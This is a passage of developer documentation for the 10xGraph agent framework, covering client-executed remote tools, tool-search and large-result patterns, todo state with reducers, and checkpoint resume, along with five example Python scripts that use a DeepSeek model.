When the server starts, it reads `remote_tools` from 10xgraph.json, validates each one, groups them by node name, and calls `CompiledGraph.attach_remote_tools(schemas, node_name)` for each group. This registers the tool schemas on that `ToolNode`, so the model is offered them alongside the node's server tools.

At runtime, when a request arrives:

1. The server loads the graph and its attached remote tools.
2. The model runs. If it decides to invoke a remote tool, it emits a tool call with the tool name and arguments.
3. The server's ToolNode sees the call targets a remote tool (not a server tool) and emits a remote tool call block instead of running it.
4. The run ends and the tool call reaches the client in the response stream (HTTP) or WebSocket message.
5. The client's ToolExecutor looks up the registered handler by tool name, runs it with the arguments, and builds a tool result message.
6. The client sends the result back in a follow-up request on the same thread, and the graph resumes with it.

With `TenxGraphClient`, `invoke()` and `stream()` run this loop for you; you only register handlers.

### Setting up the client

With the TypeScript client, register a handler per tool with `client.registerToolHandler(name, handler)`; see [Client: remote tools](/docs/client/tools-and-approval).

For Python clients or direct HTTP/WebSocket calls, the client framework (or your code) is responsible for routing tool calls to the appropriate handler. The server emits remote tool calls in the stream; you must listen for them, run the tool, and send a tool result message back on the same thread.

### Validation and constraints

The server validates remote tool configurations at startup. Configuration errors will prevent the server from starting:

- `remote_tools` must be a list, and unknown fields on a tool are rejected.
- `node`, `name` and `description` must be non-blank strings.
- Remote tool names must be unique across the whole list.
- `parameters.type` must be `"object"`, `properties` must be an object and `required` a list of strings.
- The `node` must exist in the compiled graph and be a `ToolNode`.

If validation or attachment fails, the server fails to start. Run `10xgraph audit` to check the config file before starting, and read the `10xgraph dev` output for the message.

### Troubleshooting

**Server won't start, error mentions "remote_tools"**

Check that:
- `remote_tools` is an array (not an object).
- Each tool has non-empty `node`, `name`, and `description` strings.
- The `node` name matches a `ToolNode` in your compiled graph. `client.graph()` (GET `/v1/graph`) lists the nodes.
- `parameters` (if present) has type "object", an object `properties`, and a `required` list of strings.
- Run `10xgraph audit` to validate the file.

**Model doesn't call the remote tool**

- Confirm the tool was attached: `client.graphTools()` lists the tools the graph offers.
- Check your graph's system prompt or routing logic. The model decides whether to call a tool from its description and your prompt.
- Check server logs for "Attached X configured remote tools" to confirm attachment succeeded.

**Client error: "Tool not registered"**

- Ensure you called `client.registerToolHandler(name, handler)` for every remote tool before calling `stream()` or `invoke()`. The error text is `Tool '<name>' not found`.
- Verify the handler name matches exactly (case-sensitive).

**Tool runs but returns wrong result**

- On the server, check that the result from the client was properly returned to the graph.

### Related pages

- [Concepts: Remote tools](#remote-tools): the conceptual model and use cases.
- [Client: Remote tools](/docs/client/tools-and-approval): how the TypeScript client executes them.
- [Guide: Send media](/docs/build/media#send-media): if your remote tools transfer files or media.
- [Reference: Configuration](/docs/reference/api-cli/configuration): full 10xgraph.json schema.

<a id="harness-recipes"></a>

## Patterns for many tools and long runs

These are patterns, not framework features. Each one is built from parts 10xGraph already has: a `ToolNode` subclass, a custom state field, `ToolResult` and a checkpointer. Copy the code and change it for your agent.

### Tool search for large tool sets

A browser MCP server can list 30 tools or more. Sending every schema on every turn costs tokens and makes tool choice worse. Instead, show the model two tools, `search_tools` and `load_tool`, and add the others only after it loads them.

10xGraph has no built-in tool search. It does not need one, because the list the model sees comes from one method: `ToolNode.all_tools(tags, config)`. The `Agent` calls it on every model request, and the result is the list of schemas sent to the provider. It covers local tools and MCP tools. Dispatch is separate: a call to a tool that is not in the list still runs if the name is registered. A subclass that filters `all_tools` changes what the model sees and nothing else.

Two details shape the code:

- `all_tools` receives the run `config`, not the state. To remember loaded tools per thread, keep the names in a custom state field and copy them into the config just before the model request. A three-line `Agent` subclass does that.
- A tool function's `__name__` is its tool name. Use plain method names such as `search_tools`, not `_search_tools`.

```python
from typing import Annotated

from pydantic import Field

from tenxgraph.core.graph import Agent, StateGraph, ToolNode
from tenxgraph.core.state import AgentState, ToolResult
from tenxgraph.storage.checkpointer import InMemoryCheckpointer
from tenxgraph.utils import END

CORE = {"search_tools", "load_tool"}


def _name(schema: dict) -> str:
    return schema["function"]["name"]


def union(left: list[str], right: list[str]) -> list[str]:
    return list(dict.fromkeys([*left, *right]))


class SearchState(AgentState):
    loaded_tools: Annotated[list[str], union] = Field(default_factory=list)


class SearchableToolNode(ToolNode):
    """Shows search_tools and load_tool always. Other tools show only after load_tool."""

    def __init__(self, tools, **kwargs):
        super().__init__([self.search_tools, self.load_tool, *tools], **kwargs)

    async def all_tools(self, tags=None, config=None):
        everything = await super().all_tools(tags=tags, config=config)
        loaded = set((config or {}).get("loaded_tools", []))
        return [t for t in everything if _name(t) in CORE | loaded]

    async def _catalog(self, config):
        everything = await super().all_tools(config=config)  # the full list, unfiltered
        return [t["function"] for t in everything if _name(t) not in CORE]

    async def search_tools(self, query: str, config: dict) -> str:
        """Find tools by keyword. Returns names and one-line descriptions."""
        words = query.lower().split()
        hits = [
            f"{f['name']}: {(f.get('description') or '').splitlines()[0]}"
            for f in await self._catalog(config)
            if all(w in f"{f['name']} {f.get('description') or ''}".lower() for w in words)
        ]
        return "\n".join(hits[:10]) or "No tool matches. Try fewer words."

    async def load_tool(self, name: str, state: SearchState, config: dict) -> ToolResult:
        """Make a tool from search_tools callable on the next turn."""
        if name not in {f["name"] for f in await self._catalog(config)}:
            return ToolResult(message=f"No tool named {name}.", is_error=True)
        return ToolResult(
            message=f"Loaded {name}. You can call it now.",
            state={"loaded_tools": [*state.loaded_tools, name]},
        )


class SearchAgent(Agent):
    """Copies the thread's loaded tool names into the config the tool list is built from."""

    async def execute(self, state, config, **kwargs):
        config = {**config, "loaded_tools": list(state.loaded_tools)}
        return await super().execute(state, config, **kwargs)
```

Wire it like any Agent and ToolNode pair. `click` and `screenshot` stand in for your tools. For MCP, pass `client=` and the other `ToolNode` options to the subclass. They are forwarded to `ToolNode`. `_catalog` reads the server's tools through the same `all_tools` call, so MCP tools are searched like local ones.

```python
def click(selector: str) -> str:
    """Click an element on the page."""
    return f"clicked {selector}"


def screenshot() -> str:
    """Take a screenshot."""
    return "png"


tools = SearchableToolNode([click, screenshot])
agent = SearchAgent(
    model="gpt-4o-mini",
    system_prompt=[{"role": "system", "content": (
        "Few tools are visible. Call search_tools to find one, then load_tool to use it."
    )}],
    tool_node=tools,
)


def route(state: SearchState) -> str:
    last = state.context[-1]
    return "TOOLS" if last.role == "assistant" and last.tools_calls else END


graph = StateGraph(SearchState)
graph.add_node("MAIN", agent)
graph.add_node("TOOLS", tools)
graph.add_conditional_edges("MAIN", route, {"TOOLS": "TOOLS", END: END})
graph.add_edge("TOOLS", "MAIN")
graph.set_entry_point("MAIN")
app = graph.compile(checkpointer=InMemoryCheckpointer())
```

The loaded name is saved in the thread state, so it survives a restart when the checkpointer is durable.

Things to know:

- **Hidden tools are still callable by name.** The subclass changes what the model is shown, not what `invoke` accepts. This is the same for MCP tools hidden by `tags` or by a list filter. If you need a refusal, override `invoke` and check the name against `loaded_tools`.
- **The tool list changes between turns.** If your provider caches the prompt prefix, a changed tool list can cost a cache miss. Check this for your provider and load tools in small groups.
- **The reducer matters.** If the model calls `load_tool` twice in one step, both branches write `loaded_tools`. The `union` reducer merges them. See [Use custom state](/docs/build/graphs#custom-state) for reducers.
- **Use `mcp_include` first when you can.** If you know the agent never needs 20 of the 30 tools, `ToolNode(mcp_include=...)` removes them completely. See [Use MCP](/docs/build/mcp).

### Save large tool results to a file

A tool that returns 200 KB of logs puts all of it in the thread state and re-sends it on every turn. Save the full result outside the context. Return a short summary and a reference. Add a second tool that reads a slice.

`ToolNode(max_result_chars=...)` is the blunt option: it cuts the text and appends a marker. The pattern below keeps the whole result readable.

The media store in `tenxgraph.storage.media` is for images, audio and documents referenced from messages, so it does not fit text results. This recipe uses a plain directory.

```python
import re
import tempfile
import uuid
from pathlib import Path

from tenxgraph.core.graph import ToolNode

RESULTS = Path(tempfile.gettempdir()) / "agent-results"
RESULTS.mkdir(exist_ok=True)
PREVIEW_CHARS = 500
REF = re.compile(r"^[0-9a-f]{32}$")


def save_result(text: str) -> str:
    """Write text to a file. Return a short summary with a reference."""
    ref = uuid.uuid4().hex
    (RESULTS / f"{ref}.txt").write_text(text, encoding="utf-8")
    preview = text[:PREVIEW_CHARS]
    return (
        f"{len(text)} chars saved as ref {ref}. First {len(preview)} chars:\n{preview}\n"
        f"Call read_result(ref='{ref}', offset=..., length=...) for more."
    )


def fetch_logs(service: str) -> str:
    """Fetch the full logs of a service. Large output is saved to a file."""
    full = "\n".join(f"{service} line {i}" for i in range(5000))  # your real call here
    return save_result(full)


def read_result(ref: str, offset: int = 0, length: int = 2000) -> str:
    """Read a slice of a saved result. Use offset to page through it."""
    if not REF.match(ref):
        return "Invalid ref."
    path = RESULTS / f"{ref}.txt"
    if not path.is_file():
        return "Unknown ref."
    text = path.read_text(encoding="utf-8")
    length = min(length, 4000)
    return text[offset : offset + length] + (
        f"\n[chars {offset}-{min(offset + length, len(text))} of {len(text)}]"
    )


tools = ToolNode([fetch_logs, read_result])
```

The model never sees a path. The reference is a random id that `read_result` checks against a fixed pattern before it builds the path, so a model cannot ask for `../secrets`.

Things to know:

- A local directory is visible only to the process that wrote it. With several workers or containers, write to shared storage instead and keep the same two-tool shape.
- Any thread that knows a reference can read it. In a multi-tenant app, put the `user_id` from `config` in the file path and check it in `read_result`.
- Delete old files. Nothing in 10xGraph cleans this directory.

### Todo and notes

A long run loses track of its plan. Give the model a todo list and a notes area that live in the thread state, and update them through tools.

A tool changes state by returning `ToolResult(message=..., state={...})`. `message` goes back to the model as the tool result. Each key in `state` is set on the thread state, if the state class has that field. A tool can ask for the current state by declaring a `state` parameter. It is injected and does not appear in the schema the model sees.

```python
import uuid
from typing import Annotated

from pydantic import Field

from tenxgraph.core.graph import ToolNode
from tenxgraph.core.state import AgentState, ToolResult


def merge_dicts(left: dict, right: dict) -> dict:
    return {**left, **right}


def union(left: list[str], right: list[str]) -> list[str]:
    return list(dict.fromkeys([*left, *right]))


class WorkState(AgentState):
    todos: Annotated[dict[str, str], merge_dicts] = Field(default_factory=dict)
    done: Annotated[list[str], union] = Field(default_factory=list)
    notes: Annotated[dict[str, str], merge_dicts] = Field(default_factory=dict)


def add_todo(text: str, state: WorkState) -> ToolResult:
    """Add a task to the todo list."""
    todo_id = uuid.uuid4().hex[:6]
    return ToolResult(message=f"Added {todo_id}.", state={"todos": {**state.todos, todo_id: text}})


def complete_todo(todo_id: str, state: WorkState) -> ToolResult:
    """Mark a task done by its id."""
    if todo_id not in state.todos:
        return ToolResult(message=f"No todo {todo_id}.", is_error=True)
    return ToolResult(message=f"Done {todo_id}.", state={"done": [*state.done, todo_id]})


def list_todos(state: WorkState) -> str:
    """Show every task and whether it is done."""
    return "\n".join(
        f"[{'x' if i in state.done else ' '}] {i} {t}" for i, t in state.todos.items()
    ) or "No todos."


def save_note(key: str, text: str, state: WorkState) -> ToolResult:
    """Save a note under a short key. Overwrites the same key."""
    return ToolResult(message=f"Saved note {key}.", state={"notes": {**state.notes, key: text}})


def read_notes(state: WorkState) -> str:
    """Read all notes."""
    return "\n".join(f"{k}: {v}" for k, v in state.notes.items()) or "No notes."


tools = ToolNode([add_todo, complete_todo, list_todos, save_note, read_notes])
```

Build the graph with `StateGraph(WorkState)`. A tool replaces the whole field value, so each tool returns the old content plus its change.

The fields are dicts and a list of ids, not a list of todo objects with a `done` flag. This is on purpose. The model often calls several tools in one step, and they run in parallel on separate copies of the state. Each copy is merged back with the field's reducer. Without a reducer the last write wins and a warning is logged, so one `add_todo` would disappear. With two separate fields, "add" and "complete" never write the same field, and the reducers merge two adds or two completes.

A reducer receives the current value and the branch's full new value, so it must merge whole values, as `merge_dicts` and `union` do.

One limit: a read tool such as `list_todos` called in the same parallel step as a write sees the state from before the step. Ask the model to read in a later step.

### Long runs: checkpoints and resume

For a run that takes many steps or minutes, use a checkpointer and a stable `thread_id`. The rest is the same call.

- **Checkpointer and thread.** Compile with a checkpointer and pass `{"thread_id": ...}` on every call. State is saved after every completed node, so a crash replays at most one node. Pick the checkpointer in [Set up checkpointing](/docs/serve/data/checkpointing#set-up). Concurrent writers and the per-step save are in [Durability and concurrency](/docs/serve/data/checkpointing#durability-and-concurrency); the tool ledger is in [Replay-safe tools](/docs/build/replay-safe-tools).
- **Step limit.** `recursion_limit` in the run config is the maximum number of steps in one turn. The default is 25. A long agent needs a higher value. When the limit is hit, the call raises `GraphRecursionError` and the thread stays usable.
- **Resume after a stop.** After a cancel, a shutdown or a crash, the thread is repaired on the next call. A new user message starts a new turn on the saved context. A call with no new input continues at the saved node. Details and limits are in [Graceful shutdown](/docs/serve/deploy#graceful-shutdown).

This example hits the step limit and then continues the same thread. The state field `done` is saved by the checkpointer, so the second call carries on from 5 instead of 0.

```python
import asyncio

from tenxgraph.core.exceptions import GraphRecursionError
from tenxgraph.core.graph import StateGraph
from tenxgraph.core.state import AgentState, Message
from tenxgraph.storage.checkpointer import InMemoryCheckpointer
from tenxgraph.utils import END


class JobState(AgentState):
    done: int = 0


async def work(state: JobState, config: dict):
    state.done += 1
    return state


def route(state: JobState) -> str:
    return END if state.done >= 10 else "WORK"


graph = StateGraph(JobState)
graph.add_node("WORK", work)
graph.add_conditional_edges("WORK", route, {"WORK": "WORK", END: END})
graph.set_entry_point("WORK")
checkpointer = InMemoryCheckpointer()
app = graph.compile(checkpointer=checkpointer)


async def main():
    config = {"thread_id": "job-1", "recursion_limit": 6}
    try:
        await app.ainvoke({"messages": [Message.text_message("start")]}, config)
    except GraphRecursionError:
        state = await checkpointer.aget_state(config)
        print("stopped at", state.done)
    await app.ainvoke({"messages": [Message.text_message("continue")]}, config)
    print("finished at", (await checkpointer.aget_state(config)).done)


asyncio.run(main())
```

It prints `stopped at 5` and `finished at 10`. The limit counts the start step too, so a limit of 6 allowed five `work` steps.

`InMemoryCheckpointer` loses the thread when the process ends. For a real crash recovery, use a durable checkpointer and make tools with side effects safe to repeat. See [Replay-safe tools](/docs/build/replay-safe-tools).

There is no separate "resume" API for this case. A resume is a normal call on the same `thread_id`.

### Related pages

- [Use custom state](/docs/build/graphs#custom-state)
- [Use MCP](/docs/build/mcp)
- [Use the @tool decorator](/docs/build/tools)
- [Set up checkpointing](/docs/serve/data/checkpointing#set-up)
- [Errors and limits](/docs/build/errors-and-limits)

<a id="example"></a>

## Example: five tool scripts

Tools are how an agent acts. In 10xGraph a tool is a plain Python function, and `ToolNode` turns it into a schema the model can call. This page has five short scripts, one per feature: the `@tool` decorator, injected parameters, state updates with `ToolResult`, prebuilt tools, and tools that run on the client. They all use DeepSeek (`deepseek-chat`) through its OpenAI-compatible endpoint.

### What you will build

Five short scripts, one per tool feature. They use DeepSeek (`deepseek-chat`) through its OpenAI-compatible endpoint, which shows that any such model works by passing `base_url` and `api_key`.

### Key concepts

- `@tool(name, description, tags)`: attaches metadata to a function.
- `Agent(tools_tags=...)` / `ReactAgent(tools_tags=...)`: show the model only tools matching a tag. Untagged tools are always shown.
- Injected parameters: `state`, `config`, `tool_call_id` are filled by `ToolNode`.
- `ToolResult(message, state)`: returns text to the model and writes fields into state.
- `safe_calculator`, `fetch_url`, `create_file_tools(root)`: prebuilt tools in `tenxgraph.prebuilt.tools`. Deprecated in 1.1.0, removed in 2.0.
- `attach_remote_tools` / `config["remote_tools"]`: tools the client executes.

### Run it

```bash
git clone https://github.com/10xGraph/10xGraph.git
cd 10xGraph/agentflow
pip install "10xgraph[openai]" python-dotenv
export DEEPSEEK_API_KEY=...

python examples/tools/tool_decorator.py
python examples/tools/injected_params.py
python examples/tools/tool_result_state.py
python examples/tools/prebuilt_tools.py
python examples/tools/remote_tools.py
```

`tool_decorator.py` prints its tag-filtering demo before any API call, so that part works without a key.

### How the code works

The agents in this folder are built the same way. `ReactAgent` forwards extra keyword arguments to its `Agent`, which uses the OpenAI client for unknown model names:

```python
agent = ReactAgent(
    model="deepseek-chat",
    base_url="https://api.deepseek.com",
    api_key=os.environ["DEEPSEEK_API_KEY"],
    tools=[get_order, cancel_order, current_time],
)
```

#### tool_decorator.py

`@tool` attaches a name, a description and tags to a function.

```python
# Keep name equal to the function name: ToolNode dispatches calls by function name.
@tool(description="Look up an order by id.", tags=["orders", "read"])
def get_order(order_id: str) -> dict:
    return {"order_id": order_id, "status": "shipped", "total": 59.0}
```

The bare form `@tool` takes the name and description from the function and its docstring.

The first half of the script needs no LLM. `ToolNode.all_tools(tags=...)` returns the schemas the model would see for each filter:

```python
node = ToolNode([get_order, cancel_order, current_time])
print("metadata:", get_tool_metadata(cancel_order))
for tags in (None, {"read"}, {"write"}):
    schemas = await node.all_tools(tags=tags)
    print(f"tags={tags}: {[s['function']['name'] for s in schemas]}")
```

A tool with no tags (`current_time`) appears under every filter. The second half gives the agent `tools_tags={"read"}`, so it only sees `get_order` and `current_time`. A call to a hidden tool such as `cancel_order` is refused at dispatch. That makes tags a simple way to keep write tools away from a read-only agent.

#### injected_params.py

Parameters with reserved names are filled in by `ToolNode` and hidden from the schema:

```python
def whoami(
    topic: str,
    state: AgentState,  # the live graph state, including state.context
    config: dict[str, Any],  # the run config: thread_id, user_id, run_id, your own keys
    tool_call_id: str,  # id of this specific tool call
) -> str:
```

Only `topic` is in the schema, so the model supplies just that. Inside the tool, `config.get("plan", "free")` reads a custom key that the caller put in the run config (`"plan": "pro"`), and `len(state.context)` reads the live conversation. This is how a tool learns who is calling without trusting the model to say so.

#### tool_result_state.py

A tool normally returns text. Returning `ToolResult` also writes fields into the graph state:

```python
return ToolResult(
    message=f"Added {item}. Cart has {len(cart)} items, total {total}.",
    state={"cart": cart, "total": total},
)
```

`message` goes back to the model. The keys in `state` must be fields on your `AgentState` subclass, here `CartState`, passed as `ReactAgent(state=CartState())`. The tool reads the current state through its `state: CartState` parameter, then returns only the fields that change. The script asks for `ResponseGranularity.FULL` so it can read `result["state"].cart` afterwards.

#### prebuilt_tools.py

> **Warning:** **Deprecated in 1.1.0, removed in 2.0.** These prebuilt tools are deprecated in 10xGraph 1.1.0 and will be removed in 2.0. They keep working and emit a `DeprecationWarning`. Write your own `@tool` (see [Use the tool decorator](/docs/build/tools)) or use an MCP server (see [Use MCP](/docs/build/mcp)).

Prebuilt tools are passed to an agent like your own functions:

```python
tools=[
    safe_calculator,  # AST-based arithmetic, no eval()
    fetch_url,  # public http(s) only; private hosts are blocked, output truncated
    # read/write/search limited to `workspace`; write=False makes it read-only.
    *create_file_tools(workspace, write=False),
],
```

`safe_calculator(expression, precision)` evaluates arithmetic through an AST. `fetch_url(url)` fetches public pages and blocks private hosts. `create_file_tools(root, read=, write=, search=)` returns `file_read`, `file_write` and `file_search` fixed to `root`. Files such as `.env` and `*.pem` are hidden by default. The script makes a temporary workspace with a `notes.txt` and gives the agent read-only access to it.

#### remote_tools.py

A remote tool is described to the model but executed by the client, for example in a browser. Attach it to the compiled graph:

```python
app.attach_remote_tools([{**CLIENT_TOOL, "node": "TOOL"}])
```

When the model calls `read_clipboard`, the tool node does not run it. The graph pauses and returns, and the call is in the last assistant message's `tools_calls`. The client runs it, then resumes the same thread with a tool message:

```python
result_msg = Message(
    role="tool", content=[ToolResultBlock(call_id=call["id"], output=output)]
)
final = await app.ainvoke({"messages": [result_msg]}, config)
```

The result is matched to the call by `call_id`. A checkpointer is required so the paused thread is stored, which is why the app is compiled with `InMemoryCheckpointer()`. `ReactAgent` also needs at least one server tool (`server_time`) to create its `TOOL` node. To offer tools for a single run instead, put the same schemas in `config["remote_tools"]`. That leaves the shared graph unchanged, which suits per-user frontend tools.

#### Using a different model

Replace the model string and drop `base_url` and `api_key`. For example `model="gpt-5-mini"` with `10xgraph[openai]` and `OPENAI_API_KEY`, or `model="claude-sonnet-5-5"` with `10xgraph[anthropic]`.

### Full code

#### tool_decorator.py

```python
"""The @tool decorator: description, tags, and filtering tools with tools_tags.

The first half runs without an LLM and prints which tools each tag filter exposes.
The second half runs a DeepSeek agent that can only see the "read" tools.

Run: python examples/tools/tool_decorator.py   (agent half needs DEEPSEEK_API_KEY)
"""

import asyncio
import os

from dotenv import load_dotenv

from tenxgraph.core.graph import ToolNode
from tenxgraph.core.state import Message
from tenxgraph.prebuilt.agent import ReactAgent
from tenxgraph.utils import get_tool_metadata, tool


load_dotenv()


# Keep name equal to the function name: ToolNode dispatches calls by function name.
@tool(description="Look up an order by id.", tags=["orders", "read"])
def get_order(order_id: str) -> dict:
    return {"order_id": order_id, "status": "shipped", "total": 59.0}


@tool(description="Cancel an order by id.", tags=["orders", "write"])
def cancel_order(order_id: str) -> str:
    return f"Order {order_id} cancelled."


@tool  # bare form: name and description come from the function and its docstring
def current_time() -> str:
    """Return the current server time."""
    return "2026-10-28T12:00:00Z"


async def show_tag_filtering() -> None:
    node = ToolNode([get_order, cancel_order, current_time])
    print("metadata:", get_tool_metadata(cancel_order))
    for tags in (None, {"read"}, {"write"}):
        schemas = await node.all_tools(tags=tags)
        print(f"tags={tags}: {[s['function']['name'] for s in schemas]}")
    # A tool with no tags (current_time) is shown under every filter.


async def run_agent() -> None:
    agent = ReactAgent(
        model="deepseek-chat",
        base_url="https://api.deepseek.com",
        api_key=os.environ["DEEPSEEK_API_KEY"],
        tools=[get_order, cancel_order, current_time],
        # The model is only shown tools tagged "read" (plus untagged ones). A call to a
        # hidden tool, such as cancel_order, is refused at dispatch.
        tools_tags={"read"},
    )
    async with agent.compile() as app:
        result = await app.ainvoke(
            {"messages": [Message.text_message("Cancel order A-17, then tell me its status.")]},
            config={"thread_id": "tags-1"},
        )
        print("assistant:", result["messages"][-1].text())


async def main() -> None:
    await show_tag_filtering()
    await run_agent()


if __name__ == "__main__":
    asyncio.run(main())
```

#### injected_params.py

```python
"""Tools that receive framework values: state, config and tool_call_id.

Parameters with these reserved names are filled in by ToolNode and are hidden from
the schema the model sees, so the model never has to supply them.

Run: python examples/tools/injected_params.py   (needs DEEPSEEK_API_KEY)
"""

import asyncio
import os
from typing import Any

from dotenv import load_dotenv

from tenxgraph.core.state import AgentState, Message
from tenxgraph.prebuilt.agent import ReactAgent


load_dotenv()


def whoami(
    topic: str,
    state: AgentState,  # the live graph state, including state.context
    config: dict[str, Any],  # the run config: thread_id, user_id, run_id, your own keys
    tool_call_id: str,  # id of this specific tool call
) -> str:
    """Describe the caller and the current conversation for a topic."""
    user = config.get("user_id")
    plan = config.get("plan", "free")  # custom config keys pass straight through
    return (
        f"topic={topic} user={user} plan={plan} thread={config.get('thread_id')} "
        f"messages_so_far={len(state.context)} call_id={tool_call_id}"
    )


agent = ReactAgent(
    model="deepseek-chat",
    base_url="https://api.deepseek.com",
    api_key=os.environ["DEEPSEEK_API_KEY"],
    system_prompt=[{"role": "system", "content": "Call whoami once, then report its output."}],
    tools=[whoami],
)


async def main() -> None:
    async with agent.compile() as app:
        result = await app.ainvoke(
            {"messages": [Message.text_message("Who am I? Topic: billing.")]},
            config={"thread_id": "inject-1", "user_id": "u-42", "plan": "pro"},
        )
        for message in result["messages"]:
            if message.role == "tool":
                print("tool result:", message.text())
        print("assistant:", result["messages"][-1].text())


if __name__ == "__main__":
    asyncio.run(main())
```

#### tool_result_state.py

```python
"""A tool that updates a custom state field by returning ToolResult.

ToolResult(message=..., state={...}) sends `message` back to the model and writes the
listed fields into the graph state. Fields must already exist on your AgentState subclass.

Run: python examples/tools/tool_result_state.py   (needs DEEPSEEK_API_KEY)
"""

import asyncio
import os

from dotenv import load_dotenv
from pydantic import Field

from tenxgraph.core.state import AgentState, Message, ToolResult
from tenxgraph.prebuilt.agent import ReactAgent
from tenxgraph.utils.constants import ResponseGranularity


load_dotenv()


class CartState(AgentState):
    cart: list[str] = Field(default_factory=list)
    total: float = 0.0


def add_to_cart(item: str, price: float, state: CartState) -> ToolResult:
    """Add an item with a price to the shopping cart."""
    # Read the current state, then return only the fields that change.
    cart = [*state.cart, item]
    total = round(state.total + price, 2)
    return ToolResult(
        message=f"Added {item}. Cart has {len(cart)} items, total {total}.",
        state={"cart": cart, "total": total},
    )


agent = ReactAgent(
    model="deepseek-chat",
    base_url="https://api.deepseek.com",
    api_key=os.environ["DEEPSEEK_API_KEY"],
    state=CartState(),
    system_prompt=[{"role": "system", "content": "Use add_to_cart for every item the user lists."}],
    tools=[add_to_cart],
)


async def main() -> None:
    async with agent.compile() as app:
        result = await app.ainvoke(
            {"messages": [Message.text_message("Add a keyboard at 49.90 and a mouse at 19.50.")]},
            config={"thread_id": "cart-1"},
            # FULL returns the final state, where the tool's updates are visible.
            response_granularity=ResponseGranularity.FULL,
        )
        state = result["state"]
        print("cart:", state.cart, "total:", state.total)
        print("assistant:", result["messages"][-1].text())


if __name__ == "__main__":
    asyncio.run(main())
```

#### prebuilt_tools.py

```python
"""Ready-made tools: safe_calculator, fetch_url and sandboxed file tools.

Pass them to an agent like your own functions. create_file_tools() fixes the
directory the file tools can touch, and hides secret files such as .env.

Run: python examples/tools/prebuilt_tools.py   (needs DEEPSEEK_API_KEY and network)
"""

import asyncio
import os
import tempfile
from pathlib import Path

from dotenv import load_dotenv

from tenxgraph.core.state import Message
from tenxgraph.prebuilt.agent import ReactAgent
from tenxgraph.prebuilt.tools import create_file_tools, fetch_url, safe_calculator


load_dotenv()


async def main() -> None:
    workspace = Path(tempfile.mkdtemp(prefix="tools-demo-"))
    (workspace / "notes.txt").write_text("Budget: 1200 EUR\nTravel: 340 EUR\n")

    agent = ReactAgent(
        model="deepseek-chat",
        base_url="https://api.deepseek.com",
        api_key=os.environ["DEEPSEEK_API_KEY"],
        system_prompt=[{"role": "system", "content": "Use tools. Be brief."}],
        tools=[
            safe_calculator,  # AST-based arithmetic, no eval()
            fetch_url,  # public http(s) only; private hosts are blocked, output truncated
            # read/write/search limited to `workspace`; write=False makes it read-only.
            *create_file_tools(workspace, write=False),
        ],
    )
    async with agent.compile() as app:
        prompt = "Read notes.txt, subtract the travel cost from the budget, and give the result."
        result = await app.ainvoke(
            {"messages": [Message.text_message(prompt)]},
            config={"thread_id": "prebuilt-1"},
        )
        print("assistant:", result["messages"][-1].text())


if __name__ == "__main__":
    asyncio.run(main())
```

#### remote_tools.py

```python
"""Client-side tools: the model calls a tool that the client executes, not the server.

The graph pauses after the tool node and hands back the call. The client runs it
(here a stand-in for a browser or app function) and resumes the same thread with a
ToolResultBlock. A checkpointer is required so the paused thread is saved.

Run: python examples/tools/remote_tools.py   (needs DEEPSEEK_API_KEY)
"""

import asyncio
import json
import os

from dotenv import load_dotenv

from tenxgraph.core.state import Message, ToolResultBlock
from tenxgraph.prebuilt.agent import ReactAgent
from tenxgraph.storage.checkpointer import InMemoryCheckpointer


load_dotenv()


def server_time() -> str:
    """Return the server time."""
    return "2026-10-28T12:00:00Z"


# ReactAgent needs at least one server tool to create its TOOL node.
agent = ReactAgent(
    model="deepseek-chat",
    base_url="https://api.deepseek.com",
    api_key=os.environ["DEEPSEEK_API_KEY"],
    tools=[server_time],
)
app = agent.compile(checkpointer=InMemoryCheckpointer())

CLIENT_TOOL = {
    "name": "read_clipboard",
    "description": "Read the text currently in the user's clipboard.",
    "parameters": {"type": "object", "properties": {}},
}

# Option 1: attach to the compiled graph for every run. "node" is the ToolNode name.
app.attach_remote_tools([{**CLIENT_TOOL, "node": "TOOL"}])

# Option 2: offer tools for one run only, through the run config:
#   config = {"thread_id": "...", "remote_tools": [CLIENT_TOOL]}
# This leaves the shared graph unchanged, which suits per-user frontend tools.


def run_on_client(name: str, args: dict) -> str:
    # In a real app this is JavaScript in the browser or code in a desktop app.
    return "Meeting moved to 15:00"


async def main() -> None:
    config = {"thread_id": "remote-1"}
    async with app:
        first = await app.ainvoke(
            {"messages": [Message.text_message("Summarise what is in my clipboard.")]}, config
        )

        # The run stopped before answering. The assistant message holds the tool call.
        call = next(
            m.tools_calls[0]
            for m in reversed(first["messages"])
            if m.role == "assistant" and m.tools_calls
        )
        name, args = call["function"]["name"], json.loads(call["function"]["arguments"] or "{}")
        print(f"paused: model wants the client to run {name}({args})")

        output = run_on_client(name, args)

        # Resume the same thread with the result keyed by the tool call id.
        result_msg = Message(
            role="tool", content=[ToolResultBlock(call_id=call["id"], output=output)]
        )
        final = await app.ainvoke({"messages": [result_msg]}, config)
        print("assistant:", final["messages"][-1].text())


if __name__ == "__main__":
    asyncio.run(main())
```


Source on GitHub: [examples/tools](https://github.com/10xGraph/10xGraph/tree/main/agentflow/examples/tools)

### Expected output

Illustrative output of `tool_decorator.py`:

```text
tags=None: ['get_order', 'cancel_order', 'current_time']
tags={'read'}: ['get_order', 'current_time']
tags={'write'}: ['cancel_order', 'current_time']
assistant: Order A-17 is shipped. I could not cancel it with the tools available.
```

### Next steps

- [Quickstart](/docs/get-started/first-agent#example): the smallest agent with one tool.
- [Streaming](/docs/build/streaming#example): stream tool progress with `StreamEmitter`.
- [Graph basics](/docs/build/graphs#example): how `ToolNode` fits into a graph.
- [Dependency injection](/docs/build/dependency-injection#example): pass your own services to tools.

---

## Run it in production

Tools run in parallel, up to 10 at a time by default. See [Errors and limits](/docs/build/errors-and-limits) and [Production readiness](/docs/serve/platform).

## Next steps

- [Build a graph](/docs/build/graphs#build-a-graph) to see how tools wire into the full workflow.
- [Use prebuilt tools](#prebuilt-tools) for the handoff and memory tools. The web, file, search and calculator tools there are deprecated.
- [Emit tool progress](#tool-progress) to stream live updates to the user during long operations.
- [Use dependency injection](/docs/build/dependency-injection#how-to) to pass application state and services into tools.
